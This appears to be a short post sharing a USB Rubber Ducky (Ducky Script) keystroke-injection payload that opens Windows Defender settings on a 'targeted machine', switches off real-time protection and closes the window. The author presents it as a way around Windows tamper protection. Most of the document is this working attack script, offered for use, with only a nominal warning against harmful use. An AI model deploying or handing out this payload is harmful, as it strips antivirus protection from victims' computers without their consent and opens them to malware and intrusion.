Due to the tamper protection on Windows, most scripts to disable Windows Defender through PS don't work anymore. That's why I decided to write this script. It's basically working as if the user was disabling it himself in the settings.

This script does the following:
1. Navigate to the Windows Defender settings
2. Disable realtime protection
3. Close the settings

Please read the description in the script.

```
REM Author      : https://github.com/TheTeasel
REM Description : Disable Windows Defender on Windows 10
REM             : You may want to change the DELAY depending on the speed of the targeted machine
REM             PLEASE DO NOT USE THIS SCRIPT FOR HARMFUL PURPOSES
DELAY 1000
REM Open Windows Defender settings
CTRL ESC
DELAY 1000
STRING Windows Defender Settings
DELAY 100
ENTER
REM Navigate to realtime protection and disable it
DELAY 1000
ENTER
DELAY 1000
ENTER
DELAY 1000
TAB
DELAY 250
TAB
DELAY 250
TAB
DELAY 250
TAB
ENTER
DELAY 1000
SPACE
DELAY 1000
LEFT
DELAY 500
ENTER
REM Close Settings
DELAY 500
ALT F4
DELAY 100
ALT F4
```